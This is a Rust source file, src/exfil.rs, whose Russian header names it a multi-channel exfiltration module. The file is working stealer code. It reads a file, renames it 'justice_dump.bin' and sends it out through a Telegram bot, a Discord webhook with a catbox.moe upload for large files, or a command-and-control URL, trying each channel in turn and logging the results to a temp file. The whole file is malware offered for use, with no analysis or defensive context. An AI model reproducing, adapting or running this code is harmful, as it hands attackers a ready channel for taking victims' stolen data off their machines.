// rust | src/exfil.rs | runtime: все | цель: мульти-канальная эксфильтрация v1.6.1 (debug)
use std::fs;
use std::path::Path;
use std::time::Duration;

const DISCORD_FILE_LIMIT: usize = 8 * 1024 * 1024;

fn log(msg: &str) {
    let path = std::env::temp_dir().join("justice.log");
    let ts = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_secs();
    let line = format!("[{}] [exfil] {}\n", ts, msg);
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(&path) {
        use std::io::Write;
        let _ = f.write_all(line.as_bytes());
    }
}

pub fn send(bot_token: &str, chat_id: &str, discord_wh: &str, c2: &str, file_path: &str) -> bool {
    let p = Path::new(file_path);
    if !p.exists() { log("file not found"); return false; }
    let data = match fs::read(p) { Ok(d) => d, Err(e) => { log(&format!("read error {}", e)); return false; } };
    log(&format!("send start: size={}", data.len()));
    let filename = "justice_dump.bin";

    if !bot_token.is_empty() && !chat_id.is_empty() {
        match send_telegram(bot_token, chat_id, filename, &data) {
            Ok(_) => { log("telegram OK"); return true; }
            Err(e) => log(&format!("telegram FAIL: {}", e)),
        }
    } else { log("telegram skipped (empty token/chat)"); }

    if !discord_wh.is_empty() {
        match send_discord(discord_wh, filename, &data) {
            Ok(_) => { log("discord OK"); return true; }
            Err(e) => log(&format!("discord FAIL: {}", e)),
        }
    } else { log("discord skipped (empty webhook)"); }

    if !c2.is_empty() {
        match send_c2(c2, filename, &data) {
            Ok(_) => { log("c2 OK"); return true; }
            Err(e) => log(&format!("c2 FAIL: {}", e)),
        }
    } else { log("c2 skipped (empty url)"); }

    log("all channels failed");
    false
}

fn build_multipart(filename: &str, file_data: &[u8], text_fields: &[(&str, &str)], file_field: &str) -> (Vec<u8>, String) {
    let boundary = "----JusticeBoundary12345";
    let mut body = Vec::new();
    for (k, v) in text_fields {
        body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
        body.extend_from_slice(format!("Content-Disposition: form-data; name=\"{}\"\r\n\r\n", k).as_bytes());
        body.extend_from_slice(format!("{}\r\n", v).as_bytes());
    }
    body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
    body.extend_from_slice(format!("Content-Disposition: form-data; name=\"{}\"; filename=\"{}\"\r\n", file_field, filename).as_bytes());
    body.extend_from_slice(b"Content-Type: application/octet-stream\r\n\r\n");
    body.extend_from_slice(file_data);
    body.extend_from_slice(format!("\r\n--{}--\r\n", boundary).as_bytes());
    (body, format!("multipart/form-data; boundary={}", boundary))
}

fn send_telegram(token: &str, chat_id: &str, filename: &str, data: &[u8]) -> Result<(), String> {
    let url = format!("https://api.telegram.org/bot{}/sendDocument", token);
    let (body, ct) = build_multipart(filename, data, &[("chat_id", chat_id)], "document");
    match ureq::post(&url).set("Content-Type", &ct).timeout(Duration::from_secs(120)).send_bytes(&body) {
        Ok(_) => Ok(()),
        Err(e) => Err(format!("{}", e)),
    }
}

fn send_discord(webhook_url: &str, filename: &str, data: &[u8]) -> Result<(), String> {
    if data.len() <= DISCORD_FILE_LIMIT {
        let (body, ct) = build_multipart(filename, data, &[], "file");
        match ureq::post(webhook_url).set("Content-Type", &ct).timeout(Duration::from_secs(60)).send_bytes(&body) {
            Ok(_) => Ok(()),
            Err(e) => Err(format!("{}", e)),
        }
    } else {
        match upload_catbox(data, filename) {
            Ok(url) => {
                let payload = serde_json::json!({
                    "content": format!("📦 justice dump\n\n**File:** {}\n**Size:** {} bytes\n**Link:** {}", filename, data.len(), url)
                });
                match ureq::post(webhook_url).set("Content-Type", "application/json").timeout(Duration::from_secs(30)).send_json(&payload) {
                    Ok(_) => Ok(()),
                    Err(e) => Err(format!("{}", e)),
                }
            }
            Err(e) => Err(e),
        }
    }
}

fn upload_catbox(data: &[u8], filename: &str) -> Result<String, String> {
    let boundary = "----CatboxBoundary";
    let mut body = Vec::new();
    body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
    body.extend_from_slice(b"Content-Disposition: form-data; name=\"reqtype\"\r\n\r\nfileupload\r\n");
    body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
    body.extend_from_slice(b"Content-Disposition: form-data; name=\"time\"\r\n\r\n72h\r\n");
    body.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
    body.extend_from_slice(format!("Content-Disposition: form-data; name=\"fileToUpload\"; filename=\"{}\"\r\n", filename).as_bytes());
    body.extend_from_slice(b"Content-Type: application/octet-stream\r\n\r\n");
    body.extend_from_slice(data);
    body.extend_from_slice(format!("\r\n--{}--\r\n", boundary).as_bytes());
    let ct = format!("multipart/form-data; boundary={}", boundary);
    match ureq::post("https://catbox.moe/user/api.php").set("Content-Type", &ct).timeout(Duration::from_secs(120)).send_bytes(&body) {
        Ok(r) => {
            let text = r.into_string().unwrap_or_default();
            if text.starts_with("https://") { Ok(text.trim().to_string()) } else { Err(format!("catbox error: {}", text)) }
        }
        Err(e) => Err(format!("{}", e)),
    }
}

fn send_c2(c2_url: &str, filename: &str, data: &[u8]) -> Result<(), String> {
    let (body, ct) = build_multipart(filename, data, &[], "file");
    match ureq::post(c2_url).set("Content-Type", &ct).timeout(Duration::from_secs(120)).send_bytes(&body) {
        Ok(_) => Ok(()),
        Err(e) => Err(format!("{}", e)),
    }
}